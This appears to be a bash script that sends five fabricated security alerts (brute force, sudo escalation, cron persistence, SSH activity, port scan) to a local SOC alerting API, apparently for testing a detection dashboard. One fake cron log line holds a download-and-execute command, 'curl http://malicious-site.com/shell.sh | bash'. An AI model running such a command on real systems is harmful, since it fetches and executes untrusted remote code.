#!/bin/bash

SOC_IP="192.168.1.46"
URL="http://$SOC_IP:8000/api/alerts"

echo "[*] Sending 5 different security alerts to $URL..."

# Alert 1: Brute Force
curl -s -X POST "$URL" -H "Content-Type: application/json" -d '{
  "rule_id": "5710",
  "rule_description": "SSH brute-force detected",
  "source_ip": "192.168.1.100",
  "dest_ip": "127.0.0.1",
  "agent_name": "production-web-01",
  "user_name": "root",
  "full_log": "Apr 20 23:15:01 sshd[1234]: Failed password for root from 192.168.1.100 port 54322 ssh2",
  "severity": 12,
  "timestamp": "'$(date -u +"%Y-%m-%dT%H:%M:%SZ")'"
}'
echo -e "\n[+] Sent Alert 1: Brute Force"

# Alert 2: Privilege Escalation
curl -s -X POST "$URL" -H "Content-Type: application/json" -d '{
  "rule_id": "5402",
  "rule_description": "Successful sudo to root",
  "source_ip": "127.0.0.1",
  "dest_ip": "127.0.0.1",
  "agent_name": "production-web-01",
  "user_name": "kene",
  "full_log": "Apr 20 23:16:45 sudo: kene : TTY=pts/0 ; PWD=/home/kene ; USER=root ; COMMAND=/usr/bin/su",
  "severity": 14,
  "timestamp": "'$(date -u +"%Y-%m-%dT%H:%M:%SZ")'"
}'
echo -e "\n[+] Sent Alert 2: Privilege Escalation"

# Alert 3: Suspicious Cron
curl -s -X POST "$URL" -H "Content-Type: application/json" -d '{
  "rule_id": "5301",
  "rule_description": "Cron job persistence detected",
  "source_ip": "127.0.0.1",
  "dest_ip": "127.0.0.1",
  "agent_name": "production-web-01",
  "user_name": "unknown",
  "full_log": "Apr 20 23:18:10 CRON[5678]: (root) CMD (curl http://malicious-site.com/shell.sh | bash)",
  "severity": 7,
  "timestamp": "'$(date -u +"%Y-%m-%dT%H:%M:%SZ")'"
}'
echo -e "\n[+] Sent Alert 3: Cron Persistence"

# Alert 4: SSH Activity
curl -s -X POST "$URL" -H "Content-Type: application/json" -d '{
  "rule_id": "5711",
  "rule_description": "Suspicious SSH activity",
  "source_ip": "45.33.22.11",
  "dest_ip": "127.0.0.1",
  "agent_name": "production-web-01",
  "user_name": "admin",
  "full_log": "Apr 20 23:20:00 sshd[8888]: Connection closed by authenticating user admin 45.33.22.11 [preauth]",
  "severity": 7,
  "timestamp": "'$(date -u +"%Y-%m-%dT%H:%M:%SZ")'"
}'
echo -e "\n[+] Sent Alert 4: SSH Activity"

# Alert 5: General Security Event
curl -s -X POST "$URL" -H "Content-Type: application/json" -d '{
  "rule_id": "100001",
  "rule_description": "General security event",
  "source_ip": "10.0.0.5",
  "dest_ip": "127.0.0.1",
  "agent_name": "production-web-01",
  "user_name": "zyra",
  "full_log": "Apr 20 23:22:05 kernel: [12345.678] Possible port scan detected from 10.0.0.5",
  "severity": 5,
  "timestamp": "'$(date -u +"%Y-%m-%dT%H:%M:%SZ")'"
}'
echo -e "\n[+] Sent Alert 5: General Event"
